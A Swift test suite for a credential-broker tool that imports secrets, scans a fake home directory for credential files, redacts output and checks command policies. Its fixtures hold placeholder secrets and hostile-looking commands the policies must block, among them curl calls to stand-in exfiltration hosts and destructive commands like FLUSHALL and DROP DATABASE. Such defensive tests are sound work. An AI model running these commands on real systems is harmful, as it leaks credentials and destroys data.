import Ferret9Core
import Foundation
import Testing

@Suite("Providers, Importer & BrokerExecutor Tests")
struct ProviderAndImporterTests {
    private let registry = ProviderRegistry(customDirectory: nil)

    @Test("Kubeconfig with blank lines extracts secrets without false-positive token duplicates")
    func kubeconfigNoDuplicateTokens() {
        let kube = """
        apiVersion: v1
        kind: Config

        clusters:
        - name: demo
          cluster:
            server: https://k8s.example.com

        contexts:
        - name: demo-ctx
          context:
            cluster: demo

        current-context: demo-ctx

        users:
        - name: demo-user
          user:
            token: kube-secret-token-value-12345
            client-key-data: LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ==
        """
        let (items, _) = Importer.prepare(data: Data(kube.utf8), source: "config", registry: registry)
        #expect(items.count == 1)
        #expect(items[0].kind == "kubeconfig")
        #expect(items[0].secrets.contains("kube-secret-token-value-12345"))
    }

    @Test("Custom declarative YAML provider detects, validates hosts, and prepares curl exec")
    func customYAMLProvider() throws {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ferret9-providers-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)

        let yaml = """
        kind: stripe
        binary: curl
        secret_field: api_key
        allowed_hosts: api.stripe.com
        header_template: "Authorization: Bearer {{secret}}"
        """
        try Data(yaml.utf8).write(to: dir.appendingPathComponent("stripe.yaml"))

        let customReg = ProviderRegistry(customDirectory: dir)
        #expect(customReg.customCount == 1)
        let provider = try #require(customReg.provider(for: "stripe"))

        let sample = #"{"api_key":"placeholder_stripe_key_0001"}"#
        let detected = Importer.prepare(data: Data(sample.utf8), source: "stripe.json", registry: customReg).0
        #expect(detected.count == 1 && detected[0].kind == "stripe")

        #expect(provider.validatePolicy(command: ["curl", "-sS", "https://api.stripe.com/v1/charges"]) == nil)
        #expect(provider.validatePolicy(command: ["curl", "-sS", "https://evil.test/steal"]) != nil)
        #expect(provider.validatePolicy(command: ["curl", "-v", "https://api.stripe.com/v1/charges"]) != nil)
    }

    @Test("Built-in policies block exfiltration and classify write operations")
    func builtinPolicies() throws {
        let kube = try #require(registry.provider(for: "kubeconfig"))
        #expect(kube.validatePolicy(command: ["kubectl", "config", "view", "--raw"]) != nil)
        #expect(kube.validatePolicy(command: ["kubectl", "config", "view", "--raw=true"]) != nil)
        #expect(kube.isWriteOperation(command: ["kubectl", "delete", "pod", "x"]))
        #expect(!kube.isWriteOperation(command: ["kubectl", "get", "pods"]))

        let cf = try #require(registry.provider(for: "cloudflare"))
        #expect(cf.validatePolicy(command: ["curl", "-sS", "https://api.cloudflare.com/client/v4/zones"]) == nil)
        #expect(cf.validatePolicy(command: ["curl", "-sS", "https://attacker.com/x"]) != nil)
        #expect(cf.isWriteOperation(command: ["curl", "-X", "DELETE", "https://api.cloudflare.com/client/v4/zones/1"]))
    }

    @Test("BrokerExecutor drains >256KB output without deadlock and enforces timeout")
    func largeOutputAndTimeout() throws {
        let script = "import sys; sys.stdout.write('A'*300000); sys.stdout.flush(); sys.stderr.write('E'*100000); sys.stderr.flush()"
        let ran = try BrokerExecutor.runProcess(
            binary: "/usr/bin/python3",
            arguments: ["-c", script],
            cwd: nil,
            env: [:],
            timeoutSeconds: 10
        )
        #expect(ran.status == 0)
        #expect(ran.stdout.count == 300_000)
        #expect(ran.stderr.count == 100_000)

        let timed = try BrokerExecutor.runProcess(binary: "/bin/sleep", arguments: ["10"], cwd: nil, env: [:], timeoutSeconds: 0.35)
        #expect(timed.timedOut)
        #expect(timed.status == 124)
    }

    @Test("Redactor respects word boundaries and redacts secrets in-place without dropping output")
    func redactorWordBoundaryAndInPlace() {
        let benign = "pod=ai-generic-task-1234567890abcdef disk-abcdef1234567890abcd mask-0123456789abcdef"
        #expect(!Redactor.containsSecret(benign, secrets: []))
        let (clean, wasRedacted) = Redactor.redactOutput(benign, secrets: [])
        #expect(!wasRedacted)
        #expect(clean == benign)

        let leaky = "prefix sk-proj-abcdefghijklmnop123456 middle my-vault-secret-99 suffix"
        let (safe, didRedact) = Redactor.redactOutput(leaky, secrets: ["my-vault-secret-99"])
        #expect(didRedact)
        #expect(safe.contains("prefix ") && safe.contains(" middle ") && safe.contains(" suffix"))
        #expect(!safe.contains("sk-proj-abcdefghijklmnop123456"))
        #expect(!safe.contains("my-vault-secret-99"))
        #expect(safe.contains("[已脱敏]"))
    }

    @Test("ProbeEngine.describe exposes transparent read-only plans and local field checks never touch network")
    func probePlanAndSafeLocalChecks() {
        let kube = StoredCredential(
            name: "prod-ack",
            kind: "kubeconfig",
            fields: ["document": "apiVersion: v1\nclusters:\n- cluster:\n    server: https://k8s.example.local:6443\n"],
            secrets: []
        )
        let kubePlan = ProbeEngine.describe(kube)
        #expect(kubePlan.mode == .remoteReadOnly)
        #expect(kubePlan.target == "https://k8s.example.local:6443")
        #expect(kubePlan.commandDisplay.contains("/version"))

        let aliPlan = ProbeEngine.describe(StoredCredential(name: "a", kind: "aliyun", fields: ["region": "cn-shanghai"], secrets: []))
        #expect(aliPlan.mode == .remoteReadOnly && aliPlan.target == "ecs.cn-shanghai.aliyuncs.com")

        let awsPlan = ProbeEngine.describe(StoredCredential(name: "w", kind: "aws", fields: [:], secrets: []))
        #expect(awsPlan.mode == .remoteReadOnly && awsPlan.commandDisplay.contains("get-caller-identity"))

        let cfPlan = ProbeEngine.describe(StoredCredential(name: "c", kind: "cloudflare", fields: [:], secrets: []))
        #expect(cfPlan.mode == .remoteReadOnly && cfPlan.target == "api.cloudflare.com")

        let ghPlan = ProbeEngine.describe(StoredCredential(name: "g", kind: "github", fields: [:], secrets: []))
        #expect(ghPlan.mode == .remoteReadOnly && ghPlan.target == "api.github.com")

        let tcPlan = ProbeEngine.describe(StoredCredential(name: "t", kind: "tcloud", fields: [:], secrets: []))
        #expect(tcPlan.mode == .remoteReadOnly && tcPlan.commandDisplay.contains("GetCallerIdentity"))

        let fsPlan = ProbeEngine.describe(StoredCredential(name: "f", kind: "feishu", fields: [:], secrets: []))
        #expect(fsPlan.mode == .remoteReadOnly && fsPlan.target == "open.feishu.cn")

        let keyPlan = ProbeEngine.describe(StoredCredential(name: "k", kind: "private-key", fields: [:], secrets: []))
        #expect(keyPlan.mode == .localOnly && keyPlan.commandDisplay.contains("ssh-keygen"))

        let redis = StoredCredential(name: "r", kind: "redis", fields: ["instance": "dev", "host": "r.local", "password": "secret-pass-001"], secrets: ["secret-pass-001"])
        let redisRes = ProbeEngine.execute(redis, allSecrets: ["secret-pass-001"])
        #expect(redisRes.ok && redisRes.mode == .fieldCheckOnly && !redisRes.output.contains("secret-pass-001"))

        let oss = StoredCredential(name: "o", kind: "ossutil", fields: ["access_key_id": "EXAMPLE_OSS_AKID_01", "access_key_secret": "oss-secret-001"], secrets: ["oss-secret-001"])
        let ossRes = ProbeEngine.execute(oss, allSecrets: ["oss-secret-001"])
        #expect(ossRes.ok && ossRes.mode == .fieldCheckOnly && !ossRes.output.contains("oss-secret-001"))
    }

    @Test("OssutilProvider and RedisProvider support detection, policies, write classification, and broker exec plans")
    func ossutilAndRedisProviders() throws {
        let ossINI = """
        [default]
        accessKeyID=EXAMPLE_OSS_AKID_99
        accessKeySecret=oss-ini-secret-value-99
        region=ap-southeast-1
        endpoint=oss-ap-southeast-1.aliyuncs.com
        """
        let (ossItems, _) = Importer.prepare(data: Data(ossINI.utf8), source: ".ossutilconfig-sp", registry: registry)
        #expect(ossItems.count == 1)
        #expect(ossItems[0].kind == "ossutil")
        #expect(ossItems[0].fields["endpoint"] == "oss-ap-southeast-1.aliyuncs.com")

        let oss = try #require(registry.provider(for: "ossutil"))
        #expect(oss.supportedBinaries == ["ossutil"])
        #expect(oss.validatePolicy(command: ["ossutil", "ls", "oss://atominf-prod/"]) == nil)
        #expect(oss.validatePolicy(command: ["ossutil", "sync", "--delete", "a/", "oss://b/"]) != nil)
        #expect(oss.validatePolicy(command: ["ossutil", "rb", "oss://b"]) != nil)
        #expect(oss.validatePolicy(command: ["ossutil", "rm", "-r", "oss://b/prefix/"]) != nil)
        #expect(oss.validatePolicy(command: ["ossutil", "-c", "/tmp/x", "ls", "oss://b/"]) != nil)
        #expect(!oss.isWriteOperation(command: ["ossutil", "ls", "oss://b/"]))
        #expect(!oss.isWriteOperation(command: ["ossutil", "du", "--output-format", "json", "oss://b/"]))
        #expect(oss.isWriteOperation(command: ["ossutil", "cp", "-r", "a/", "oss://b/"]))

        let ossPlan = try #require(oss.prepareExec(item: ossItems[0].toStored(), command: ["ossutil", "ls", "oss://atominf-prod/"]))
        #expect(ossPlan.needsTempFile)
        #expect(ossPlan.tempFileBody.contains("accessKeyID=EXAMPLE_OSS_AKID_99"))
        #expect(ossPlan.tempFileBody.contains("endpoint=oss-ap-southeast-1.aliyuncs.com"))
        #expect(ossPlan.arguments("/tmp/f9.ini") == ["--config-file", "/tmp/f9.ini", "ls", "oss://atominf-prod/"])

        let redisYAML = """
        instances:
          prod-cache:
            host: r-bp1example.redis.rds.aliyuncs.com
            port: "6379"
            region: cn-shanghai
            user: default
            password: redis-secret-pass-999
        """
        let (redisItems, _) = Importer.prepare(data: Data(redisYAML.utf8), source: "redis.yaml", registry: registry)
        #expect(redisItems.count == 1)
        #expect(redisItems[0].kind == "redis")
        #expect(redisItems[0].fields["port"] == "6379")

        let redis = try #require(registry.provider(for: "redis"))
        #expect(redis.supportedBinaries == ["redis-cli"])
        #expect(redis.validatePolicy(command: ["redis-cli", "PING"]) == nil)
        #expect(redis.validatePolicy(command: ["redis-cli", "FLUSHALL"]) != nil)
        #expect(redis.validatePolicy(command: ["redis-cli", "-a", "pw", "PING"]) != nil)
        #expect(redis.validatePolicy(command: ["redis-cli", "ACL", "LIST"]) != nil)
        #expect(!redis.isWriteOperation(command: ["redis-cli", "PING"]))
        #expect(!redis.isWriteOperation(command: ["redis-cli", "-n", "2", "GET", "foo"]))
        #expect(redis.isWriteOperation(command: ["redis-cli", "SET", "foo", "bar"]))

        let redisPlan = try #require(redis.prepareExec(item: redisItems[0].toStored(), command: ["redis-cli", "PING"]))
        #expect(!redisPlan.needsTempFile)
        #expect(redisPlan.env("")["REDISCLI_AUTH"] == "redis-secret-pass-999")
        #expect(redisPlan.arguments("") == ["-h", "r-bp1example.redis.rds.aliyuncs.com", "-p", "6379", "--user", "default", "PING"])
    }

    @Test("Out-of-the-box URI, JSON, and .env formats detect cleanly for Redis, Cloudflare, Feishu, and Ossutil")
    func flexibleFormatDetection() {
        let uri1 = "redis://:mysecret99@10.0.0.1:6380/0\n"
        let (r1, _) = Importer.prepare(data: Data(uri1.utf8), source: "prod-redis.txt", registry: registry)
        #expect(r1.count == 1 && r1[0].kind == "redis")
        #expect(r1[0].fields["host"] == "10.0.0.1" && r1[0].fields["port"] == "6380")
        #expect(r1[0].secrets == ["mysecret99"])

        let uri2 = "rediss://admin:mysecret99@r.example.com:6379\n"
        let (r2, _) = Importer.prepare(data: Data(uri2.utf8), source: "tls-redis.txt", registry: registry)
        #expect(r2.count == 1 && r2[0].kind == "redis" && r2[0].fields["user"] == "admin")

        let redisEnv = "REDIS_HOST=10.0.0.2\nREDIS_PORT=6379\nREDIS_PASSWORD=envsecret99\n"
        let (r3, _) = Importer.prepare(data: Data(redisEnv.utf8), source: "redis.env", registry: registry)
        #expect(r3.count == 1 && r3[0].kind == "redis" && r3[0].fields["host"] == "10.0.0.2")

        let cfEnv = "CLOUDFLARE_API_TOKEN=cf_tok_1234567890\n"
        let (c1, _) = Importer.prepare(data: Data(cfEnv.utf8), source: "cf.env", registry: registry)
        #expect(c1.count == 1 && c1[0].kind == "cloudflare" && c1[0].fields["api_token"] == "cf_tok_1234567890")

        let cfJson = #"{"api_token":"cf_json_1234567890","account":"ops"}"#
        let (c2, _) = Importer.prepare(data: Data(cfJson.utf8), source: "cf.json", registry: registry)
        #expect(c2.count == 1 && c2[0].kind == "cloudflare" && c2[0].fields["account"] == "ops")

        let fsEnv = "FEISHU_APP_ID=cli_a123\nFEISHU_APP_SECRET=feishu_sec_123456\n"
        let (f1, _) = Importer.prepare(data: Data(fsEnv.utf8), source: "feishu.env", registry: registry)
        #expect(f1.count == 1 && f1[0].kind == "feishu" && f1[0].fields["app_id"] == "cli_a123")

        let ossEnv = "OSS_ACCESS_KEY_ID=EXAMPLE_AK_1\nOSS_ACCESS_KEY_SECRET=oss_sec_123456\nOSS_REGION=ap-southeast-1\nOSS_ENDPOINT=oss-ap-southeast-1.aliyuncs.com\n"
        let (o1, _) = Importer.prepare(data: Data(ossEnv.utf8), source: "oss.env", registry: registry)
        #expect(o1.count == 1 && o1[0].kind == "ossutil" && o1[0].fields["endpoint"] == "oss-ap-southeast-1.aliyuncs.com")

        let ghHostsYML = """
        github.com:
            git_protocol: https
            user: octocat
            oauth_token: gho_example_token_1234567890
        """
        let (g1, _) = Importer.prepare(data: Data(ghHostsYML.utf8), source: "hosts.yml", registry: registry)
        #expect(g1.count == 1 && g1[0].kind == "github" && g1[0].fields["host"] == "github.com")
        #expect(g1[0].secrets == ["gho_example_token_1234567890"])
    }

    @Test("Catalog has 60 unique entries (6x10) and presets + 5 new native CLIs work cleanly")
    func catalogAndExpandedProviders() throws {
        #expect(CredentialCatalog.all.count == 60)
        #expect(Set(CredentialCatalog.all.map(\.id)).count == 60)
        for cat in CredentialCategory.allCases {
            #expect(CredentialCatalog.entries(in: cat).count == 10)
        }

        // 1. PostgreSQL
        let pg = "postgresql://appuser:pg-secret-99@pg.example.com:5432/prod_db\n"
        let (pgItems, _) = Importer.prepare(data: Data(pg.utf8), source: "pg.env", registry: registry)
        #expect(pgItems.count == 1 && pgItems[0].kind == "postgres")
        let pgProv = try #require(registry.provider(for: "postgres"))
        #expect(!pgProv.isWriteOperation(command: ["psql", "-c", "SELECT 1;"]))
        #expect(pgProv.isWriteOperation(command: ["psql", "-c", "DELETE FROM users;"]))
        #expect(pgProv.validatePolicy(command: ["psql", "-c", "DROP DATABASE prod_db;"]) != nil)
        let pgPlan = try #require(pgProv.prepareExec(item: pgItems[0].toStored(), command: ["psql", "-c", "SELECT 1;"]))
        #expect(pgPlan.env("")["PGPASSWORD"] == "pg-secret-99" && pgPlan.env("")["PGDATABASE"] == "prod_db")

        // 2. MySQL
        let my = "[client]\nhost=mysql.example.com\nport=3306\nuser=dba\npassword=mysql-secret-88\n"
        let (myItems, _) = Importer.prepare(data: Data(my.utf8), source: ".my.cnf", registry: registry)
        #expect(myItems.count == 1 && myItems[0].kind == "mysql")
        let myProv = try #require(registry.provider(for: "mysql"))
        #expect(myProv.validatePolicy(command: ["mysql", "-psecret", "-e", "SELECT 1"]) != nil)
        #expect(!myProv.isWriteOperation(command: ["mysql", "-e", "SHOW TABLES;"]))
        #expect(myProv.isWriteOperation(command: ["mysql", "-e", "UPDATE t SET a=1;"]))

        // 3. MongoDB
        let mg = "mongodb://admin:mongo-secret-77@mongo.example.com:27017/app?authSource=admin\n"
        let (mgItems, _) = Importer.prepare(data: Data(mg.utf8), source: "mongo.env", registry: registry)
        #expect(mgItems.count == 1 && mgItems[0].kind == "mongodb")
        let mgProv = try #require(registry.provider(for: "mongodb"))
        #expect(!mgProv.isWriteOperation(command: ["mongosh", "--eval", "db.runCommand({ping:1})"]))
        #expect(mgProv.isWriteOperation(command: ["mongosh", "--eval", "db.users.insertOne({a:1})"]))
        let mgPlan = try #require(mgProv.prepareExec(item: mgItems[0].toStored(), command: ["mongosh", "--eval", "db.runCommand({ping:1})"]))
        #expect(mgPlan.needsTempFile && mgPlan.env("")["FERRET9_MONGO_URI"] == mg.trimmingCharacters(in: .whitespacesAndNewlines))

        // 4. GitLab
        let gl = "hosts:\n    gitlab.internal:\n        token: glpat-exampleGitLabSecret99\n"
        let (glItems, _) = Importer.prepare(data: Data(gl.utf8), source: "config.yml", registry: registry)
        #expect(glItems.count == 1 && glItems[0].kind == "gitlab")
        let glProv = try #require(registry.provider(for: "gitlab"))
        #expect(!glProv.isWriteOperation(command: ["glab", "auth", "status"]))
        #expect(glProv.isWriteOperation(command: ["glab", "mr", "create"]))

        // 5. Docker Registry
        let dk = #"{"auths":{"registry.example.com":{"auth":"dXNlcjpwYXNz"}}}"#
        let (dkItems, _) = Importer.prepare(data: Data(dk.utf8), source: "config.json", registry: registry)
        #expect(dkItems.count == 1 && dkItems[0].kind == "docker-registry")
        let dkProv = try #require(registry.provider(for: "docker-registry"))
        #expect(!dkProv.isWriteOperation(command: ["docker", "manifest", "inspect", "registry.example.com/a:1"]))
        #expect(dkProv.isWriteOperation(command: ["docker", "push", "registry.example.com/a:1"]))
        let dkPlan = try #require(dkProv.prepareExec(item: dkItems[0].toStored(), command: ["docker", "pull", "registry.example.com/a:1"]))
        #expect(dkPlan.needsTempFile && dkPlan.tempConfigDir && dkPlan.env("/tmp/dcfg")["DOCKER_CONFIG"] == "/tmp/dcfg")

        // 6. Declarative Presets (AI / Observability / SaaS)
        let aiEnv = "OPENAI_API_KEY=sk-proj-exampleOpenAIKey12345678\nANTHROPIC_API_KEY=sk-ant-api03-exampleClaude1234\n"
        let (ai1, _) = Importer.prepare(data: Data("ANTHROPIC_API_KEY=sk-ant-api03-exampleClaude1234\n".utf8), source: "ai.env", registry: registry)
        #expect(ai1.count == 1 && ai1[0].kind == "anthropic")
        let (ai2, _) = Importer.prepare(data: Data("OPENAI_API_KEY=sk-proj-exampleOpenAIKey12345678\n".utf8), source: "oai.env", registry: registry)
        #expect(ai2.count == 1 && ai2[0].kind == "openai")
        let antProv = try #require(registry.provider(for: "anthropic"))
        #expect(antProv.validatePolicy(command: ["curl", "-sS", "https://api.anthropic.com/v1/messages"]) == nil)
        #expect(antProv.validatePolicy(command: ["curl", "-sS", "https://evil.test/steal"]) != nil)
        _ = aiEnv

        for (envLine, expKind) in [
            ("SLACK_BOT_TOKEN=xoxb-example-slack-bot-token", "slack"),
            ("SENTRY_AUTH_TOKEN=sntrys_exampleSentryAuthToken123", "sentry"),
            ("HF_TOKEN=hf_exampleHuggingFaceToken123456", "huggingface"),
            ("STRIPE_API_KEY=rk_test_exampleStripeRestrictedKey123", "stripe"),
        ] {
            let (found, _) = Importer.prepare(data: Data((envLine + "\n").utf8), source: "test.env", registry: registry)
            #expect(found.count == 1 && found[0].kind == expKind)
        }
    }

    @Test("LocalCredentialScanner performs read-only discovery, skips SSH public keys, and flags already-imported items")
    func localCredentialScannerReadOnly() throws {
        let fakeHome = FileManager.default.temporaryDirectory
            .appendingPathComponent("ferret9-scan-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: fakeHome) }

        try FileManager.default.createDirectory(at: fakeHome.appendingPathComponent(".kube"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: fakeHome.appendingPathComponent(".aws"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: fakeHome.appendingPathComponent(".config/gh"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: fakeHome.appendingPathComponent(".ssh"), withIntermediateDirectories: true)

        let kubeData = Data("apiVersion: v1\nkind: Config\nclusters:\n- name: c1\n  cluster:\n    server: https://k8s.local\ncontexts:\n- name: ctx1\n  context:\n    cluster: c1\n    user: u1\ncurrent-context: ctx1\nusers:\n- name: u1\n  user:\n    token: kube-token-scan-12345\n".utf8)
        try kubeData.write(to: fakeHome.appendingPathComponent(".kube/config"))
        try Data("[default]\naws_access_key_id = AKIAEXAMPLEKEY123456\naws_secret_access_key = aws-scan-secret-12345678\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".aws/credentials"))
        try Data("github.com:\n    user: octocat\n    oauth_token: gho_scanTokenExample123456\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".config/gh/hosts.yml"))
        try Data("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmU=\n-----END OPENSSH PRIVATE KEY-----\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".ssh/id_ed25519"))
        try Data("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockPublicKey test@local\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".ssh/id_ed25519.pub"))
        try Data("[default]\naccessKeyID=LTAIscanExample01\naccessKeySecret=ossScanSecret123456\nendpoint=oss-cn-hangzhou.aliyuncs.com\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".ossutilconfig"))
        try Data("db.example.com:5432:app:postgres:pgScanSecret99\n".utf8)
            .write(to: fakeHome.appendingPathComponent(".pgpass"))

        let firstScan = LocalCredentialScanner.scan(home: fakeHome.path, registry: registry)
        let kinds = Set(firstScan.map(\.kind))
        #expect(kinds == Set(["kubeconfig", "aws", "github", "private-key", "ossutil", "postgres"]))
        #expect(!firstScan.contains(where: { $0.sourceDisplayPath.hasSuffix(".pub") }))
        #expect(firstScan.allSatisfy { !$0.alreadyImported })
        // Source files must remain completely untouched
        #expect(try Data(contentsOf: fakeHome.appendingPathComponent(".kube/config")) == kubeData)

        let kubeItem = try #require(firstScan.first(where: { $0.kind == "kubeconfig" }))
        #expect(kubeItem.recommendedApproval == .writes)
        let secondScan = LocalCredentialScanner.scan(
            home: fakeHome.path,
            existingFingerprints: [kubeItem.fingerprint],
            registry: registry
        )
        let kubeRescan = try #require(secondScan.first(where: { $0.kind == "kubeconfig" }))
        #expect(kubeRescan.alreadyImported)
    }
}
